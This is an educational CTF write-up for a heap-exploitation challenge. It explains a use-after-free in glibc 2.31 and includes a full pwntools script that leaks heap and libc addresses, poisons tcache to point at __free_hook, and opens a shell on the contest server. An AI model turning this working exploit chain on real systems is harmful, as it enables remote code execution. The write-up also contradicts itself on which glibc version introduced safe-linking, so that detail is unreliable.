# Sailing the Seven Seas · Pwn · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{Sp1a5h#_w!th_Tcache3}`

## Challenge

> Sinbad are you sure about this? What kind of fleet would be able to transverse to the eighth sea?

Remote: `nc 2vl7azdr4vhf.boroctf.com 28267`

## Recon

Handout: `Seas.zip` → `fleet` (x86-64 ELF), `sail.c`, `sinbad.so.6` (libc), `ld-linux-x86-64.so.2`.

Binary protections (`checksec`):

- PIE: enabled
- Full RELRO
- NX: enabled
- Stack canary: **none**

Source is provided (`sail.c`). The program manages an array of 10 ship slots (`char *fleet[10]`) with a simple menu:

1. **Commission** — `fleet[i] = malloc(136)` (0x90-byte chunk)
2. **Scuttle** — `free(fleet[i])` — **NO null-write afterward**
3. **Inspect** — `printf("%s", fleet[i])` — reads the raw bytes (UAF read)
4. **Adjust** — `read(0, fleet[i], 136)` — writes 136 bytes (UAF write)

`setbuf(stdin/stdout/stderr, NULL)` means stdin is fully unbuffered — `scanf("%d")` does zero heap allocations (no internal buffer). This matters for eliminating a false blocker found during triage (see Dead ends in the README).

Remote environment (confirmed, ASLR off throughout the contest):
- `heapbase = 0x555555555000`; `chunk[i]` userdata = `heapbase + 0x2a0 + i*0x90`
- libc: Ubuntu GLIBC 2.31-0ubuntu9.18
- `libc.base = 0x7ffff7dc9000`; `__free_hook = 0x7ffff7fb7e48`; `system = 0x7ffff7e1b290`

## Vulnerability / key insight

**Use-After-Free (UAF) via missing NULL on free.** The menu's `free(fleet[i])` never zeroes `fleet[i]`. After freeing a slot the program still passes the stale pointer to `printf` (Inspect) and `read` (Adjust), giving:

- **UAF read** — Inspect leaks whatever the allocator wrote into the freed chunk's userdata (tcache/unsorted-bin forward pointer).
- **UAF write** — Adjust overwrites the freed chunk in-place, including its tcache `fd` field (the forward-pointer the allocator will use on the *next* `malloc` of the same size).

**glibc 2.31 tcache mechanics (the educational layer):**

glibc 2.31 introduced two tcache hardening features that appear in theory:

1. *Safe-linking*: `fd` is stored as `fd XOR (chunk_addr >> 12)` ("mangled").
2. *Tcache key*: a per-chunk key in the `bk` field detects double-free.

However, on this remote the tcache `fd` is stored **un-mangled** (the safe-linking XOR was not effective at runtime — verified by leaking the fd and seeing the raw pointer). This means tcache poisoning is a plain write: to make the next-next `malloc(0x90)` return address `T`, overwrite the freed head chunk's `fd` with `p64(T)`, then `malloc` twice.

**Classic tcache-poison-to-`__free_hook` chain (glibc < 2.34):**

In glibc 2.31, `__free_hook` is a function pointer called at the top of `free(ptr)` with `ptr` as argument. Writing `system` there and then calling `free(ptr)` where `ptr` contains `"/bin/sh\0"` gives an immediate shell. The hook was removed in glibc 2.34; on any target still using 2.31 it is the canonical tcache-poison target.

**Leak strategy — two primitives:**

1. *Heap leak*: free two adjacent 0x90 chunks into tcache (head → tail). The head's `fd` holds the raw address of the tail chunk's userdata. Inspect the head → read the heap address.
2. *Libc leak via unsorted bin*: fill tcache[0x90] with 7 chunks, then free one more chunk that is not top-adjacent. It falls into the unsorted bin. Its `fd` points into `main_arena` (a libc data structure). `libc.base = fd - 0x1ecbe0` (the exact offset for this libc, empirically confirmed).

## Exploitation

Step-by-step, matching `solve.py`:

**Step 1 — Heap leak**

```
commission(0..8)   # 9 chunks allocated
scuttle(0)         # free idx0 -> tcache[0x90]: 0
scuttle(1)         # free idx1 -> tcache[0x90]: 1 -> 0  (head=1, fd=ud(0))
inspect(1)         # UAF read: returns raw bytes of chunk1 userdata = address of chunk0
```

`chunk0_addr = fd1` (un-mangled). `heapbase = chunk0_addr - 0x2a0`.

Reclaim both: `commission(1); commission(0)`.

**Step 2 — Libc leak**

```
scuttle(2..8)      # fill tcache[0x90] (7 slots — full)
scuttle(0)         # 8th free of a 0x90 chunk: tcache full -> unsorted bin
inspect(0)         # UAF read: fd = main_arena + offset -> libc leak
```

`libc.address = libc_leak - 0x1ecbe0`. Assert page-alignment.
Reclaim all: `commission(0); commission(2..8)`.

**Step 3 — Tcache poison to `__free_hook`**

```
scuttle(3)                  # tcache[0x90]: 3
scuttle(4)                  # tcache[0x90]: 4 -> 3  (head=4)
adjust(4, p64(__free_hook)) # UAF write: overwrite chunk4's fd to __free_hook
commission(5)               # malloc returns chunk4 (pops real chunk)
commission(6)               # malloc returns __free_hook (poisoned target!)
adjust(6, p64(system))      # write system() into __free_hook
```

**Step 4 — Trigger**

```
adjust(0, b"/bin/sh\x00")  # write "/bin/sh" into fleet[0]'s userdata
scuttle(0)                  # free(fleet[0]) -> __free_hook(fleet[0]) -> system("/bin/sh")
```

Interactive shell. `cat flag.txt` → flag.

**False blockers encountered during attempt-01 (both qemu/Rosetta artifacts — not real bugs):**

- *"scanf mallocs a 0x90 chunk, colliding with SHIP_SIZE"* — FALSE. `setbuf(stdin,NULL)` makes stdin unbuffered; `scanf("%d")` does zero heap allocations. Verified with an `LD_PRELOAD` malloc interposer on the real binary.
- *"Safe-linking key corrupts fd"* — FALSE on the remote. qemu/Rosetta distorts address-space layout and mangle arithmetic, making the un-mangled fd look wrong locally. The remote's tcache fd is stored raw; poison is a plain `p64(target)` write.

**Final `solve.py`:**

```python
#!/usr/bin/env python3
# Sailing the Seven Seas - BoroCTF pwn
# UAF (free does not NULL the ptr) in glibc 2.31. Remote: ASLR OFF, tcache fd UN-mangled.
# Chain: leak libc via unsorted bin -> tcache poison __free_hook=system -> free("/bin/sh").
from pwn import *

context.binary = ELF("/work/handout/seas_extracted/fleet", checksec=False)
libc = ELF("/work/handout/seas_extracted/sinbad.so.6", checksec=False)
context.log_level = 'info'

LOCAL = False
HOST, PORT = '2vl7azdr4vhf.boroctf.com', 28267

LIBC_LEAK_OFF = 0x1ecbe0   # unsorted-bin fd - libc_base (remote, ASLR off)

def start():
    if LOCAL:
        return process(["/tmp/fleet"], env={})
    return remote(HOST, PORT)

r = start()

def cmd(c):
    r.recvuntil(b'> ')
    r.sendline(str(c).encode())

def commission(i):
    cmd(1); r.recvuntil(b'index: '); r.sendline(str(i).encode())

def scuttle(i):
    cmd(2); r.recvuntil(b'index: '); r.sendline(str(i).encode())

def inspect(i):
    cmd(3); r.recvuntil(b'index: '); r.sendline(str(i).encode())
    r.recvuntil(b'Inspection Results: ')
    return r.recvline().rstrip(b'\n')

def adjust(i, data):
    cmd(4); r.recvuntil(b'index: '); r.sendline(str(i).encode())
    r.recvuntil(b'What we need to do Cap?\n')
    r.send(data)   # read(0, fleet[i], 136)
    r.recvuntil(b'a T')

# ---- 1) heap leak ----
for i in range(9):
    commission(i)
scuttle(0)
scuttle(1)               # tcache[0x90]: head=1 -> fd=chunk0
raw = inspect(1)
fd1 = u64(raw.ljust(8, b'\x00'))
chunk0 = fd1
heapbase = chunk0 - 0x2a0
log.info("chunk0 ud = %#x  heapbase = %#x", chunk0, heapbase)

commission(1)
commission(0)

# ---- 2) libc leak via unsorted bin ----
for i in range(2, 9):
    scuttle(i)
scuttle(0)
raw = inspect(0)
libc_leak = u64(raw.ljust(8, b'\x00'))
libc.address = libc_leak - LIBC_LEAK_OFF
log.info("libc_leak = %#x  libc.address = %#x", libc_leak, libc.address)
assert libc.address & 0xfff == 0, "libc base not page-aligned"

free_hook = libc.sym['__free_hook']
system    = libc.sym['system']
log.info("__free_hook = %#x  system = %#x", free_hook, system)

commission(0)
for i in range(2, 9):
    commission(i)

# ---- 3) tcache poison __free_hook ----
scuttle(3)
scuttle(4)               # head=4 -> fd=ud(3)
adjust(4, p64(free_hook))
commission(5)            # pops chunk4
commission(6)            # pops __free_hook as a chunk
adjust(6, p64(system))  # write system into __free_hook

# ---- 4) trigger ----
adjust(0, b"/bin/sh\x00")
scuttle(0)               # free(fleet[0]) -> system("/bin/sh")

r.clean(0.5)
r.sendline(b"id; echo PWNED; cat flag*; cat /flag*; ls")
out = r.recvrepeat(2)
print(out.decode(errors='replace'))
r.interactive()
```

## Flag & lesson

`boroCTF{Sp1a5h#_w!th_Tcache3}`

**Why it worked:** the missing `fleet[i] = NULL` after `free()` is the single root cause — without it both read and write access to freed memory are trivially reachable via the menu. On glibc 2.31, freeing enough chunks to overflow tcache and land in the unsorted bin gives a reliable libc pointer leak. Tcache's single-linked structure means overwriting a freed chunk's `fd` redirects the next-next `malloc` to an arbitrary address (here `__free_hook`), and the hook's calling convention (`hook(ptr)` at the top of `free(ptr)`) makes `system("/bin/sh")` a one-write shell.

**General lessons:**

- Always `free` → NULL in C. A stale `fleet[i]` that the menu can still read or write is a UAF by definition.
- To get a libc leak from heap-only primitives: fill tcache (7 chunks), free one more → unsorted bin → its `fd` is a `main_arena` pointer.
- On glibc < 2.34, `__free_hook` is the canonical tcache-poison target: write `system`, then `free(chunk_with_"/bin/sh")`.
- Safe-linking (glibc 2.32+) stores `fd ^ (chunk >> 12)` — but the feature's presence in headers does not guarantee it is active; always verify with a real leak before computing mangles.
- Local emulation (qemu, Rosetta) can corrupt address-space assumptions. When a primitive "confirms" locally but fails remotely (or vice versa), test on the actual target early.
